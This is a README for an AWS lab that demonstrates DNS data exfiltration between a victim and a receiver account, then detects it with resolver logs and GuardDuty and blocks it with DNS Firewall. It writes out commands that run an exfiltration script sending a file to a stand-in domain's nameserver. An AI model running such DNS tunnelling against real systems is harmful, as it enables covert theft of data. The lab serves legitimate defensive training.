# DNS Data Exfiltration Lab

Two-account AWS lab demonstrating DNS data exfiltration and detection.

## Prerequisites

- Two AWS accounts (victim and receiver)
- Existing VPC with a public subnet in each account
- A domain registered in Route 53 (Account B)

## Provisioned resources

**Account A (victim):** EC2 instance (Amazon Linux 2023, SSM access), GuardDuty detector, VPC Flow Logs, Route 53 Resolver Query Logs, DNS Firewall rule group (optional)

**Account B (receiver):** EC2 instance (Amazon Linux 2023, SSM access, public IP, UDP/53 open)

**Domain:** `your-domain.example` (registered in Route 53, Account B)

**DNS delegation:**

```
dns.your-domain.example  →  NS  →  ns1.your-domain.example
ns1.your-domain.example  →  A   →  <receiver-public-ip>
```

## Architecture

![DNS exfiltration architecture](images/dns-exfil-architecture.png)

## Step 1: Deploy Account B infrastructure

```bash
cd terraform/account-b
cp terraform.tfvars.example terraform.tfvars
# Edit terraform.tfvars with your values
terraform init && terraform apply
```

## Step 2: Start the DNS receiver (Account B)

```bash
aws ssm start-session --target <your-instance-id>
```

Copy `scripts/dns_receiver.py` to `/tmp/dns_receiver.py`, then:

```bash
DOMAIN=your-domain.example sudo python3 /tmp/dns_receiver.py 2>&1 | tee /tmp/exfil_received.log
```

Optional — packet capture in a second session:

```bash
sudo tcpdump -i any -n port 53 -l | grep your-domain.example
```

## Step 3: Deploy Account A infrastructure

```bash
cd terraform/account-a
cp terraform.tfvars.example terraform.tfvars
# Edit terraform.tfvars with your values
terraform init && terraform apply
```

## Step 4: Deploy detection (Account A)

```bash
cd terraform/account-a-detection
terraform init && terraform apply
```

Creates:
- GuardDuty detector
- VPC Flow Logs → `/vpc/dns-exfil-flow-logs`
- Route 53 Resolver Query Logs → `/route53/dns-exfil-resolver-logs`

## Step 5: Test DNS delegation (Account A)

```bash
aws ssm start-session --target <your-instance-id>
dig +short test.dns.your-domain.example
# Expected: 1.2.3.4
```

## Step 6: Generate baseline traffic (Account A)

```bash
for domain in amazon.com aws.amazon.com google.com github.com stackoverflow.com \
  docs.aws.amazon.com s3.amazonaws.com ec2.amazonaws.com; do
    dig +short "$domain" > /dev/null 2>&1
    sleep 2
done
```

Verify logs are flowing:

```bash
aws logs tail /route53/dns-exfil-resolver-logs --since 5m --region <your-region>
```

## Step 7: Run the exfiltration (Account A)

Create a test file:

```bash
cat << 'EOF' > /tmp/verysecret.txt
PROJECT UNICORN - CLASSIFIED
=============================
Budget: $4,200,069
Codename: Operation Rubber Duck
Lead: Agent Fluffington

WIFI PASSWORD: CorrectHorseBatteryStaple
ROOT PASSWORD: admin123 (please don't tell security)
EOF
```

Run the exfil script:

```bash
DOMAIN=dns.your-domain.example /tmp/exfil.sh /tmp/verysecret.txt
```

## Step 8: Check logs (Account A)

```bash
# Resolver Query Logs — shows full domain names including exfil payloads
aws logs tail /route53/dns-exfil-resolver-logs --since 10m --region <your-region>

# VPC Flow Logs — DNS traffic will not appear here
aws logs tail /vpc/dns-exfil-flow-logs --since 10m --region <your-region>

# GuardDuty findings
aws guardduty list-findings --detector-id <your-detector-id> --region <your-region>
aws guardduty get-findings --detector-id <your-detector-id> --finding-ids <your-finding-id> --region <your-region>
```

## Step 9: Deploy DNS Firewall (Account A)

```bash
cd terraform/account-a-firewall
terraform init && terraform apply
# Provide your domain and VPC ID when prompted
```

Re-run the exfil script — queries will return NXDOMAIN and the receiver gets nothing:

```bash
DOMAIN=dns.your-domain.example /tmp/exfil.sh /tmp/verysecret.txt
```

Verify the block in Resolver Query Logs:

```bash
aws logs tail /route53/dns-exfil-resolver-logs --since 5m --region <your-region>
# Blocked queries appear with rcode: NXDOMAIN
```

## Cleanup

```bash
cd terraform/account-a-firewall && terraform destroy
cd terraform/account-a-detection && terraform destroy
cd terraform/account-a && terraform destroy
cd terraform/account-b && terraform destroy
```
